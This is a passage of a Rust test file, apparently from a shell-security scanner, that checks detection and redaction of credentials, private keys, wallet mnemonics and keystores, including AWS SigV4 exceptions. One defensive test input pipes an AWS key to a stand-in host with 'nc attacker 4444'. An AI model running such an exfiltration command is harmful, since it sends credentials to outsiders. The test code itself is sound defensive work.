        for pattern in &KNOWN_PATTERNS {
            // Other tests may already have warmed the shared registry.
            let local = CredentialPattern {
                compiled: OnceLock::new(),
                ..*pattern
            };
            for input in ["printf '%s' hello", "github_pat_", long.as_str()] {
                assert!(local.regex_for(input).is_none(), "{}", local.label);
                assert!(local.compiled.get().is_none(), "{}", local.label);
            }
        }
    }

    #[test]
    fn provider_dispatch_keeps_order_multiplicity_and_contextual_suppression() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let key = "AKIAIOSFODNN7EXAMPLE";
        let export = format!("export AWS_ACCESS_KEY_ID={key}");
        let signed = format!(
            "https://bucket.example/file?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential={key}%2Fscope&X-Amz-Signature=abc"
        );
        let token = format!("github_pat_{}", "λ".repeat(82));
        let mixed = format!("printf '%s' {token} '{signed}' {key} {token} λ{token}");
        for context in [ScanContext::Exec, ScanContext::Paste, ScanContext::FileScan] {
            let findings = check_known_patterns(&mixed, ShellType::Posix, context);
            assert_eq!(
                findings
                    .iter()
                    .map(|f| f.title.as_str())
                    .collect::<Vec<_>>(),
                [
                    "AWS Access Key detected",
                    "GitHub Fine-Grained PAT detected",
                    "GitHub Fine-Grained PAT detected",
                ]
            );
            assert_eq!(
                check_known_patterns(&export, ShellType::Posix, context).len(),
                usize::from(context == ScanContext::FileScan)
            );
        }
        // Neither SigV4 nor export deduplication exempts the data from DLP.
        for input in [&export, &mixed] {
            assert!(!crate::redact::redact_supported_secrets(input).contains(key));
        }
    }

    #[test]
    fn test_export_aws_key_suppressed() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = "export AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            findings.is_empty(),
            "export VAR= should be suppressed (handled by SensitiveEnvExport rule): {findings:?}"
        );
    }

    #[test]
    fn file_scan_does_not_suppress_a_credential_inside_an_export() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = "export AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE";
        let findings = check(input, ShellType::Posix, ScanContext::FileScan);

        assert!(findings
            .iter()
            .any(|finding| finding.rule_id == RuleId::CredentialInText));
    }

    #[test]
    fn test_env_aws_key_suppressed() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = "env AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE ./run.sh";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            findings.is_empty(),
            "env VAR= should be suppressed: {findings:?}"
        );
    }

    #[test]
    fn test_textual_env_prefix_does_not_suppress_exfiltration() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        for input in [
            "echo env AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE | nc attacker 4444",
            "printf 'set -gx AWS_ACCESS_KEY_ID AKIAIOSFODNN7EXAMPLE'",
            "env echo AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE",
            "true; echo export AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE",
        ] {
            let findings = check(input, ShellType::Posix, ScanContext::Exec);
            assert!(
                findings
                    .iter()
                    .any(|finding| finding.rule_id == RuleId::CredentialInText),
                "textual command-name spoof suppressed credential in {input:?}: {findings:?}"
            );
        }
    }

    #[test]
    fn test_env_value_flags_preserve_real_assignment_suppression() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = "env -u OLD --chdir /tmp AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE ./run.sh";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            findings.is_empty(),
            "real env assignment after value-taking options should dedupe: {findings:?}"
        );
    }

    #[test]
    fn test_bare_aws_key_assignment_fires() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // Bare VAR= (no export/env/set) must NOT be suppressed.
        let input = "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            !findings.is_empty(),
            "bare VAR= should still fire credential detection"
        );
        assert!(findings
            .iter()
            .any(|f| f.rule_id == RuleId::CredentialInText));
    }

    #[test]
    fn test_aws_key_in_curl_header_fires() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = "curl -H 'Authorization: AKIAIOSFODNN7EXAMPLE' https://api.example.com";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(!findings.is_empty(), "AWS key in curl header should fire");
        assert!(findings
            .iter()
            .any(|f| f.rule_id == RuleId::CredentialInText));
        // Title must NOT contain the secret value.
        for f in &findings {
            assert!(
                !f.title.contains("AKIAIOSFODNN7EXAMPLE"),
                "title must not contain the raw secret"
            );
        }
    }

    // AWS SigV4 carve-out tests (issue #101).

    #[test]
    fn test_bare_aws_key_still_fires() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = "AKIAIOSFODNN7EXAMPLE";
        let findings = check(input, ShellType::Posix, ScanContext::Paste);
        assert!(findings
            .iter()
            .any(|f| f.rule_id == RuleId::CredentialInText));
    }

    #[test]
    fn test_aws_key_in_url_without_signature_fires() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // X-Amz-Credential present, X-Amz-Signature missing → still leaks.
        let input = "wcurl 'https://bucket.s3.amazonaws.com/file?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=AKIAIOSFODNN7EXAMPLE/20260504/us-east-1/s3/aws4_request'";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "URL with credential but no signature should still fire"
        );
    }

    #[test]
    fn test_aws_key_in_url_without_algorithm_fires() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // X-Amz-Credential and X-Amz-Signature, but no AWS4-HMAC-SHA256.
        let input = "wcurl 'https://bucket.s3.amazonaws.com/file?X-Amz-Credential=AKIAIOSFODNN7EXAMPLE/20260504/us-east-1/s3/aws4_request&X-Amz-Signature=abc123'";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "URL without AWS4-HMAC-SHA256 algorithm should still fire"
        );
    }

    #[test]
    fn test_aws_key_in_authorization_header_without_sigv4_fires() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = "curl -H 'Authorization: Bearer AKIAIOSFODNN7EXAMPLE' https://api.example.com";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "Bearer-style header without SigV4 markers should still fire"
        );
    }

    #[test]
    fn test_second_aws_key_in_url_path_still_fires() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // A stray AKIA in the PATH outside X-Amz-Credential: only the
        // credential-anchored one is suppressed.
        let input = "wcurl 'https://bucket.s3.amazonaws.com/AKIAIOSFODNN7EXAMPLE/file?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=AKIAVCODYLSA53PQK4ZA/20260504/us-east-1/s3/aws4_request&X-Amz-Signature=abc'";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "stray AKIA in URL path must still fire even when SigV4 markers are present"
        );
    }

    #[test]
    fn test_s3_presigned_url_suppressed() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = "wcurl 'https://bucket.s3.amazonaws.com/file?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=AKIAVCODYLSA53PQK4ZA/20260504/us-east-1/s3/aws4_request&X-Amz-Date=20260504T034020Z&X-Amz-Expires=300&X-Amz-SignedHeaders=host&X-Amz-Signature=68e7c9aa09da959dc65bbbaa92b228251ccdda14e4d0dc5842e5e1037c76123e'";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            !findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "fully-formed SigV4 pre-signed URL must not flag credential_in_text; got {findings:?}"
        );
    }

    #[test]
    fn test_s3_presigned_url_url_encoded_credential_value_suppressed() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // %2F-encoded X-Amz-Credential value (issue #101); url::Url decodes it so
        // AKIA still matches.
        let input = "wcurl 'https://bucket.s3.amazonaws.com/file?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=AKIAVCODYLSA53PQK4ZA%2F20260504%2Fus-east-1%2Fs3%2Faws4_request&X-Amz-Date=20260504T034020Z&X-Amz-Expires=300&X-Amz-SignedHeaders=host&X-Amz-Signature=68e7c9aa09da959dc65bbbaa92b228251ccdda14e4d0dc5842e5e1037c76123e'";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            !findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "URL-encoded credential scope must still be suppressed; got {findings:?}"
        );
    }

    #[test]
    fn test_aws_sigv4_authorization_header_suppressed() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = "curl -H 'Authorization: AWS4-HMAC-SHA256 Credential=AKIAVCODYLSA53PQK4ZA/20260504/us-east-1/s3/aws4_request, SignedHeaders=host, Signature=68e7c9aa09da959dc65bbbaa92b228251ccdda14e4d0dc5842e5e1037c76123e' https://s3.amazonaws.com/bucket/file";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            !findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "SigV4 Authorization header must not flag credential_in_text; got {findings:?}"
        );
    }

    #[test]
    fn test_aws_sigv4_authorization_header_lowercased_suppressed() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // Lowercase header name — ASCII-case-insensitive match must work.
        let input = "curl -H 'authorization: AWS4-HMAC-SHA256 Credential=AKIAVCODYLSA53PQK4ZA/20260504/us-east-1/s3/aws4_request, SignedHeaders=host, Signature=abc' https://s3.amazonaws.com/bucket/file";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            !findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "lowercase authorization header must still be suppressed; got {findings:?}"
        );
    }

    #[test]
    fn test_second_aws_key_after_sigv4_header_still_fires() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // Span anchoring regression: the same AKIA in the URL after the closing
        // quote must still fire (only the in-Credential= one is suppressed).
        let input = "curl -H 'Authorization: AWS4-HMAC-SHA256 Credential=AKIAVCODYLSA53PQK4ZA/20260504/us-east-1/s3/aws4_request, SignedHeaders=host, Signature=abc' https://example.com/AKIAVCODYLSA53PQK4ZA";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "second AKIA after a SigV4 Authorization header must still fire; got {findings:?}"
        );
    }

    #[test]
    fn test_same_aws_key_in_other_header_after_sigv4_still_fires() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // The same key in a separate non-SigV4 header must still flag.
        let input = "curl -H 'Authorization: AWS4-HMAC-SHA256 Credential=AKIAVCODYLSA53PQK4ZA/20260504/us-east-1/s3/aws4_request, SignedHeaders=host, Signature=abc' -H 'X-Custom-Key: AKIAVCODYLSA53PQK4ZA' https://example.com/";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "AKIA in a separate non-SigV4 header after a SigV4 header must still fire; got {findings:?}"
        );
    }

    #[test]
    fn test_same_aws_key_in_body_after_sigv4_still_fires() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // SigV4 header followed by the same key string in a POST body.
        let input = "curl -X POST -H 'Authorization: AWS4-HMAC-SHA256 Credential=AKIAVCODYLSA53PQK4ZA/20260504/us-east-1/s3/aws4_request, SignedHeaders=host, Signature=abc' -d 'leaked=AKIAVCODYLSA53PQK4ZA' https://example.com/";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "AKIA in body data after a SigV4 header must still fire; got {findings:?}"
        );
    }

    #[test]
    fn test_malformed_unquoted_authorization_header_does_not_suppress() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // No comma after `Credential=` → not valid SigV4; suppression must reject
        // it, else the value span swallows the next AKIA.
        let input = "Authorization: AWS4-HMAC-SHA256 Credential=AKIAVCODYLSA53PQK4ZA Signature=abc https://example.com/AKIAVCODYLSA53PQK4ZA";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "malformed unquoted SigV4 header must NOT suppress; got {findings:?}"
        );
    }

    #[test]
    fn test_reordered_query_params_suppressed() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // Same SigV4 markers, different param order (query_pairs is order-agnostic).
        let input = "wcurl 'https://bucket.s3.amazonaws.com/file?X-Amz-Signature=abc&X-Amz-Credential=AKIAVCODYLSA53PQK4ZA/20260504/us-east-1/s3/aws4_request&X-Amz-Algorithm=AWS4-HMAC-SHA256'";
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            !findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "reordered SigV4 query params must still be suppressed; got {findings:?}"
        );
    }

    #[test]
    fn test_non_ascii_prefix_does_not_panic() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // Multi-byte UTF-8 before the URL: byte-window scanning must respect
        // char boundaries. Passes if there's no panic.
        let input = "echo «attempt» wcurl 'https://bucket.s3.amazonaws.com/file?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=AKIAVCODYLSA53PQK4ZA/20260504/us-east-1/s3/aws4_request&X-Amz-Signature=abc'";
        let _ = check(input, ShellType::Posix, ScanContext::Exec);
    }

    #[test]
    fn test_a3t_variant_detected() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = "A3T1IOSFODNN7EXAMPLE";
        let findings = check(input, ShellType::Posix, ScanContext::Paste);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "A3T-prefixed AWS key variant should be detected"
        );
    }

    #[test]
    fn test_slack_token_detected() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = concat!(
            "xoxb-",
            "123456789012-",
            "123456789012-",
            "AbCdEfGhIjKlMnOpQrStUvWx"
        );
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "valid Slack token should be detected"
        );
    }

    #[test]
    fn test_slack_token_does_not_match_word_suffix() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = concat!(
            "xoxb-",
            "123456789012-",
            "123456789012-",
            "AbCdEfGhIjKlMnOpQrStUvWx",
            "_suffix"
        );
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            findings
                .iter()
                .all(|f| f.rule_id != RuleId::CredentialInText),
            "Slack token regex should not match when a word suffix extends the token"
        );
    }

    #[test]
    fn test_sendgrid_segmented_key_detected() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let key = format!("SG.{}.{}", "A".repeat(22), "b".repeat(43));
        let findings = check(&key, ShellType::Posix, ScanContext::Exec);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "valid segmented SendGrid key should be detected: {findings:?}"
        );
    }

    #[test]
    fn twilio_api_key_matches_sk_but_not_public_account_sid() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let secret = format!("SK{}", "a".repeat(32));
        let public_sid = format!("AC{}", "b".repeat(32));
        let secret_findings = check(&secret, ShellType::Posix, ScanContext::Exec);
        let sid_findings = check(&public_sid, ShellType::Posix, ScanContext::Exec);
        assert!(secret_findings
            .iter()
            .any(|finding| finding.rule_id == RuleId::CredentialInText));
        assert!(sid_findings
            .iter()
            .all(|finding| finding.rule_id != RuleId::CredentialInText));
    }

    #[test]
    fn test_sendgrid_invalid_unsegmented_shape_not_detected() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let invalid = format!("SG.{}", "A".repeat(66));
        let findings = check(&invalid, ShellType::Posix, ScanContext::Exec);
        assert!(
            findings
                .iter()
                .all(|f| f.rule_id != RuleId::CredentialInText),
            "unsegmented non-SendGrid shape must stay a negative control: {findings:?}"
        );
    }

    #[test]
    fn detection_cost_armor_gate_covers_the_registry_and_unicode_separators() {
        for (id, source) in PRIVATE_KEY_HEADERS {
            let hir = regex_syntax::Parser::new().parse(source).unwrap();
            let prefixes = regex_syntax::hir::literal::Extractor::new()
                .limit_class(0)
                .extract(&hir);
            let literals = prefixes
                .literals()
                .expect("header needs a finite literal prefix");
            assert!(!literals.is_empty(), "{id}");
            assert!(
                literals
                    .iter()
                    .all(|prefix| prefix.as_bytes().starts_with(PRIVATE_KEY_BEGIN.as_bytes())),
                "{id}"
            );
        }
        for (input, expected) in [
            ("-----BEGIN\u{2003}PRIVATE KEY-----\nQUJD", 1),
            ("-----BEGIN\tRSA PRIVATE KEY-----\\nQUJD", 1),
            (
                "-----BEGIN PGP PRIVATE KEY BLOCK-----\nVersion: fixture\n\nQUJD",
                1,
            ),
            ("-----BEGIN PRIVATE KEY-----\n-----END PRIVATE KEY-----", 0),
            ("----BEGIN PRIVATE KEY-----\nQUJD", 0),
        ] {
            let findings = check_private_keys(input);
            assert_eq!(findings.len(), expected, "{input:?}");
            for finding in findings {
                assert_eq!(finding.rule_id, RuleId::PrivateKeyExposed);
                assert_eq!(finding.severity, Severity::Critical);
                assert!(
                    matches!(finding.evidence.as_slice(), [Evidence::Text { detail }] if detail == "Matched private key armor with a Base64-like payload")
                );
            }
        }
    }

    #[test]
    fn detection_cost_generic_operators_keep_quotes_and_paste_scope() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let value = "xK9mP2vL7nR4wQ8jF3hB6dT1yC5uA0eG";
        for operator in ["=", ":", ":=", "=>", "<-", ">", " ", "≤"] {
            for quote in ["'", "\"", "`", ""] {
                let input =
                    format!("map[\"to\u{212A}en\"]\u{2003}{operator}\t{quote}{value}{quote}");
                let expected = GENERIC_SECRET_RE.is_match(&input);
                assert_eq!(expected, !matches!(operator, " " | "≤"), "{input:?}");
                for context in [ScanContext::Exec, ScanContext::Paste, ScanContext::FileScan] {
                    let findings = check(&input, ShellType::Posix, context);
                    let generic = findings
                        .iter()
                        .filter(|finding| finding.rule_id == RuleId::HighEntropySecret);
                    assert_eq!(
                        generic.count(),
                        usize::from(expected && context == ScanContext::Paste),
                        "{context:?} {input:?}"
                    );
                }
            }
        }
    }

    #[test]
    fn detection_cost_armor_keeps_evidence_across_policy_overrides() {
        let _state = tirith_test_support::GlobalStateGuard::new().unwrap();
        let input = "printf '-----BEGIN\u{2003}PRIVATE KEY-----\\nQUJD'";
        let ctx = crate::engine::AnalysisContext {
            input: input.to_string(),
            shell: ShellType::Posix,
            scan_context: ScanContext::Exec,
            raw_bytes: None,
            interactive: false,
            cwd: None,
            file_path: None,
            repo_root: None,
            is_config_override: false,
            clipboard_html: None,
            card_ref: None,
            clipboard_source: crate::clipboard::ClipboardSourceState::Unread,
            python_inspect_inherited: false,
            cdpath_inherited: false,
            interactive_comments: true,
        };
        let base = crate::policy::Policy::default();
        let override_policy = crate::policy::Policy::try_parse_yaml(
            "severity_overrides: {private_key_exposed: high}",
        )
        .unwrap();
        let expected = check_private_keys(input);
        assert_eq!(expected.len(), 1);
        for (policy, severity) in [
            (&base, Severity::Critical),
            (&override_policy, Severity::High),
            (&base, Severity::Critical),
        ] {
            let verdict = crate::engine::analyze_with_policy_without_bypass(&ctx, policy);
            let found = verdict
                .findings
                .iter()
                .find(|finding| finding.rule_id == RuleId::PrivateKeyExposed)
                .unwrap();
            assert_eq!(found.severity, severity);
            assert_eq!(found.title, expected[0].title);
            assert_eq!(found.evidence, expected[0].evidence);
        }
    }

    #[test]
    fn test_private_key_detected() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = "-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA0Z3VS5JJcds3xfn/yGaV...\n-----END RSA PRIVATE KEY-----";
        let findings = check(input, ShellType::Posix, ScanContext::Paste);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::PrivateKeyExposed),
            "private key block should be detected: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .filter(|f| f.rule_id == RuleId::PrivateKeyExposed)
                .all(|f| f.severity == Severity::Critical),
            "private key should be Critical severity"
        );
    }

    #[test]
    fn test_pgp_private_key_detected() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // The second [[private_key_pattern]] must be detected too (not just the
        // first), and it must be Critical. Regression guard for the `.first()` →
        // iterate-all change.
        let input = "-----BEGIN PGP PRIVATE KEY BLOCK-----\nlQdGBF3...\n-----END PGP PRIVATE KEY BLOCK-----";
        let findings = check(input, ShellType::Posix, ScanContext::Paste);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::PrivateKeyExposed
                    && f.severity == Severity::Critical),
            "PGP private key block should be detected as Critical: {findings:?}"
        );
    }

    #[test]
    fn test_truncated_private_key_headers_still_detected() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        for input in [
            "-----BEGIN RSA PRIVATE KEY-----\nMIIEprivatebody",
            "-----BEGIN PGP PRIVATE KEY BLOCK-----\nlQdGprivatebody",
        ] {
            let findings = check(input, ShellType::Posix, ScanContext::Paste);
            assert!(
                findings.iter().any(|f| {
                    f.rule_id == RuleId::PrivateKeyExposed && f.severity == Severity::Critical
                }),
                "truncated private key must still be detected: {findings:?}"
            );
        }
    }

    #[test]
    fn test_pem_private_key_still_detected_alongside_pgp() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // Adding the PGP pattern must not regress the original PEM pattern.
        let input =
            "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1r\n-----END OPENSSH PRIVATE KEY-----";
        let findings = check(input, ShellType::Posix, ScanContext::Paste);
        assert_eq!(
            findings
                .iter()
                .filter(|f| f.rule_id == RuleId::PrivateKeyExposed)
                .count(),
            1,
            "PEM key should fire exactly once (PGP pattern must not double-match): {findings:?}"
        );
    }

    #[test]
    fn test_openai_project_key_detected() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = "sk-proj-aB3xK9mP2qR7tV1wY5zC4dF8gH6jL0nQsT2uW4xZ0";
        let findings = check(input, ShellType::Posix, ScanContext::Paste);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::CredentialInText),
            "OpenAI sk-proj- key should be detected: {findings:?}"
        );
    }

    #[test]
    fn test_generic_entropy_detected() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = r#"secret_key = "xK9mP2vL7nR4wQ8jF3hB6dT1yC5uA0eG""#;
        let findings = check(input, ShellType::Posix, ScanContext::Paste);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::HighEntropySecret),
            "high-entropy secret should be detected in paste context: {findings:?}"
        );
    }

    #[test]
    fn test_generic_entropy_skipped_in_exec() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // Exec scan context: generic detection should NOT run.
        let input = r#"secret_key = "xK9mP2vL7nR4wQ8jF3hB6dT1yC5uA0eG""#;
        let findings = check(input, ShellType::Posix, ScanContext::Exec);
        assert!(
            !findings
                .iter()
                .any(|f| f.rule_id == RuleId::HighEntropySecret),
            "generic entropy should be skipped in exec context"
        );
    }

    #[test]
    fn test_readable_password_not_flagged() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = r#"password = "hello_world""#;
        let findings = check(input, ShellType::Posix, ScanContext::Paste);
        assert!(
            !findings
                .iter()
                .any(|f| f.rule_id == RuleId::HighEntropySecret),
            "readable password should not be flagged as high-entropy: {findings:?}"
        );
    }

    #[test]
    fn test_p_random_ported_correctly() {
        // Anchors against ripsecrets behaviour.
        assert!(p_random(b"hello_world") < 1.0 / 1e6);
        assert!(p_random(b"xK9mP2vL7nR4wQ8jF3hB6dT1yC5uA0eG") > 1.0 / 1e4);
        assert!(p_random(b"rT8vN1kL5qW3mC7xH2jP9sD4fB6yZ0uA") > 1.0 / 1e4);
    }

    #[test]
    fn max_length_entropy_candidate_has_bounded_runtime() {
        let candidate =
            b"0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz+/0123456789ABCDEFGHIJKLMNOP";
        assert_eq!(candidate.len(), 90);
        assert!(p_random(candidate).is_finite());
    }

    #[test]
    fn test_is_random_basic() {
        assert!(!is_random(b"hello_world"));
        assert!(is_random(b"xK9mP2vL7nR4wQ8jF3hB6dT1yC5uA0eG"));
    }

    #[test]
    fn deterministic_patterns_run_in_file_scan_but_entropy_does_not() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input = "AKIAIOSFODNN7EXAMPLE";
        let findings = check(input, ShellType::Posix, ScanContext::FileScan);
        assert_eq!(
            findings
                .iter()
                .filter(|finding| finding.rule_id == RuleId::CredentialInText)
                .count(),
            1,
            "FileScan must own the deterministic provider finding exactly once: {findings:?}"
        );
        let entropy = check(
            r#"secret_key = \"xK9mP2vL7nR4wQ8jF3hB6dT1yC5uA0eG\""#,
            ShellType::Posix,
            ScanContext::FileScan,
        );
        assert!(entropy
            .iter()
            .all(|finding| finding.rule_id != RuleId::HighEntropySecret));
    }

    #[test]
    fn file_scan_keeps_provider_credentials_inside_shell_assignments() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        for input in [
            "export AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE",
            "env AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE command",
            "set -gx AWS_ACCESS_KEY_ID AKIAIOSFODNN7EXAMPLE",
            "export AWS_SECRET_C04=AKIAIOSFODNN7EXAMPLE",
        ] {
            let findings = check(input, ShellType::Posix, ScanContext::FileScan);
            assert_eq!(
                findings
                    .iter()
                    .filter(|finding| finding.rule_id == RuleId::CredentialInText)
                    .count(),
                1,
                "FileScan must retain exactly one deterministic provider finding: {findings:?}"
            );
        }
    }

    #[test]
    fn public_rpc_endpoint_assignment_is_not_a_credential() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let findings = check(
            "export RPC_URL=https://rpc.example",
            ShellType::Posix,
            ScanContext::FileScan,
        );
        assert!(findings.iter().all(|finding| !matches!(
            finding.rule_id,
            RuleId::CredentialInText | RuleId::HighEntropySecret
        )));
    }

    #[test]
    fn web3_structural_findings_never_include_secret_values() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let key = format!("0x{}1", "0".repeat(63));
        let mnemonic = "abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon about";
        let input = format!("PRIVATE_KEY={key}\nmnemonic={mnemonic}");
        let findings = check(&input, ShellType::Posix, ScanContext::FileScan);
        assert!(findings
            .iter()
            .any(|finding| finding.title == "EVM private key detected"));
        assert!(findings
            .iter()
            .any(|finding| finding.title == "BIP-39 recovery phrase detected"));
        let output = serde_json::to_string(&findings).unwrap();
        assert!(!output.contains(&key));
        assert!(!output.contains(mnemonic));
        assert!(!format!("{findings:?}").contains(&key));
    }

    #[test]
    fn checksum_valid_mnemonic_is_detected_and_redacted_in_exec_context() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let mnemonic = "abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon about";
        let input = format!("cast wallet import deployer --mnemonic {mnemonic}");
        let findings = check(&input, ShellType::Posix, ScanContext::Exec);
        assert!(findings
            .iter()
            .any(|finding| finding.title == "BIP-39 recovery phrase detected"));
        let output = serde_json::to_string(&findings).unwrap();
        assert!(!output.contains(mnemonic), "{output}");
        let redacted = crate::redact::redact(&input);
        assert!(!redacted.contains(mnemonic));
        assert!(!redacted.contains("abandon"));
        assert!(!redacted.contains("about"));
    }

    #[test]
    fn hostile_bip39_run_reports_analysis_incomplete_without_secret_evidence() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let input =
            "abandon ".repeat(crate::sensitive_assets::MAX_BIP39_CHECKSUM_CANDIDATES / 5 + 64);
        let findings = check(&input, ShellType::Posix, ScanContext::FileScan);
        assert!(findings
            .iter()
            .any(|finding| finding.rule_id == RuleId::AnalysisIncomplete));
        let serialized = serde_json::to_string(&findings).unwrap();
        assert!(!serialized.contains(&input));
        assert!(!serialized.contains("abandon abandon"));
    }

    #[test]
    fn encrypted_keystore_is_high_not_critical() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let keystore = r#"{"version":3,"crypto":{"cipher":"aes-128-ctr","cipherparams":{"iv":"00000000000000000000000000000000"},"ciphertext":"0011","kdf":"scrypt","kdfparams":{"dklen":32,"salt":"00000000000000000000000000000000"},"mac":"0000000000000000000000000000000000000000000000000000000000000000"}}"#;
        let findings = check(keystore, ShellType::Posix, ScanContext::FileScan);
        assert!(findings.iter().any(|finding| {
            finding.title == "Encrypted wallet keystore detected"
                && finding.severity == Severity::High
        }));
        assert!(findings
            .iter()
            .all(|finding| finding.severity != Severity::Critical));
    }

    #[test]
    fn test_fish_set_space_suppressed() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
